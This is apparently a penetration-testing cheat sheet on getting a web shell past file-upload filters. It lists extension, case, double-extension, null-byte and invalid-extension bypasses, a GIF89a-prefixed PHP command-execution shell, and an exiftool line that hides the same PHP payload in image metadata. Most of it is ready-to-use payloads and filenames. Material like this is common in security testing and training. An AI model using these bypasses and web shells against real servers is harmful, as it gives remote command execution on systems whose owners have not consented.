## FIND WHICH EXTENSION IS ALLOW TO BE UPLOADED
We're going to use Intruder (used for automating customised attacks).
To begin, make a wordlist with the following extensions in:

![](https://i.imgur.com/ED153Nx.png) 

Now make sure BurpSuite is configured to intercept all your browser traffic. Upload a file, once this request is captured, send it to the Intruder. Click on "Payloads" and select the "Sniper" attack type.
Click the "Positions" tab now, find the filename and "Add §" to the extension. It should look like so:
 
![](https://i.imgur.com/6dxnzq6.png)

### Bypass File Upload Filtering

One common way to gain a shell is actually not really a vulnerability, but a feature! Often times it is possible to upload files to the webserver. This can be abused byt just uploading a reverse shell. The ability to upload shells are often hindered by filters that try to filter out files that could potentially be malicious. So that is what we have to bypass.

### Rename it
We can rename our shell and upload it as shell.php.jpg. It passed the filter and the file is executed as php.

* **php** phtml, .php, .php3, .php4, .php5, and .inc

* **asp** asp, .aspx

* **perl** .pl, .pm, .cgi, .lib

* **jsp** .jsp, .jspx, .jsw, .jsv, and .jspf

* **Coldfusion** .cfm, .cfml, .cfc, .dbm

### GIF89a;
If they check the content. Basically you just add the text "GIF89a;" before you shell-code. So it would look something like this:

`GIF89a;`
`<?`
`system($_GET['cmd']);//or you can insert your complete shell code`
`?>`


### In image
`exiftool -Comment='<?php echo "<pre>"; system($_GET['cmd']); ?>' lo.jpg`
Exiftool is a great tool to view and manipulate exif-data. 
Then I had to rename the file
**mv lo.jpg lo.php.jpg**

### Nullbyte
References
http://www.securityidiots.com/Web-Pentest/hacking-website-by-shell-uploading.html

https://www.owasp.org/index.php/Unrestricted_File_Upload http://repository.root-me.org/Exploitation%20-%20Web/EN%20-%20Webshells%20In%20PHP,%20ASP,%20JSP,%20Perl,%20And%20ColdFusion.pdf



### Try other executable extensions.
First we have have multiple php extensions which developer might have forgot so we can rename our file to 
* shell.php1
* shell.php2
* shell.php2
* shell.php4
* shell.php5
* shell.phtml
We can even try executing **perl shell** with an extention **.pl or .cgi**.

### Bypass Case Sensitive Filter.
If all are nicely blacklisted we can still try changing case to see if the filter is case sensitive or not, in simple words try out:
* shell.PhP
* shell.Php1
* shell.PhP2
* shell.pHP2
* shell.pHp4
* shell.PHp5
* shell.PhtMl

### Idiotic Regex filter bypass.
Very few times you can come around a file extention check using regex, such cases might lead to a regex failure. Here the programmer might have made a bad regex which is only checking the presence of ".jpg" in filename, so such cases can be bypassed with using double extension like **shell.jpg.php** and so on.


### Bypassing the Extension White Listing

In some cases developers have used the extension white listing, bypassing such security is usually web server or Language based bypasses. Its a case when developer is not allowing any other extention other than some white listed extensions, such as lets say its a image upload function so only **jpg,jpeg,gif,png,bmp** etc are only allowed. We can try the following tricks:

1. Null Byte Injection
1. Bypass using Double Extension
1. Invalid Extension Bypass

**Null Byte Injection**
Our first trick is Null byte injection where some times when we insert a filename like **shell.php%00.jpg** the part after **%00** got nulled by the language and the file gets uploaded with the name **shell.php**.

**Bypass using Double Extension**
In such cases we can use **shell.php.jpg, shell.php:.jpg, shell.php;.jpg** sometimes it might lead to shell execution but usually its a webserver or OS based bypass. So we cant really blame the programmer in such cases. But leaving the filenames unchanged is a bad programming practice.

**Invalid Extension Bypass**
Here is another server side exploit, sometimes when we use extensions like .test which is not recognized by the operating system, then the first extension is used, so we can try uploading **shell.php.test**.

Credits: http://www.securityidiots.com/Web-Pentest/hacking-website-by-shell-uploading.html
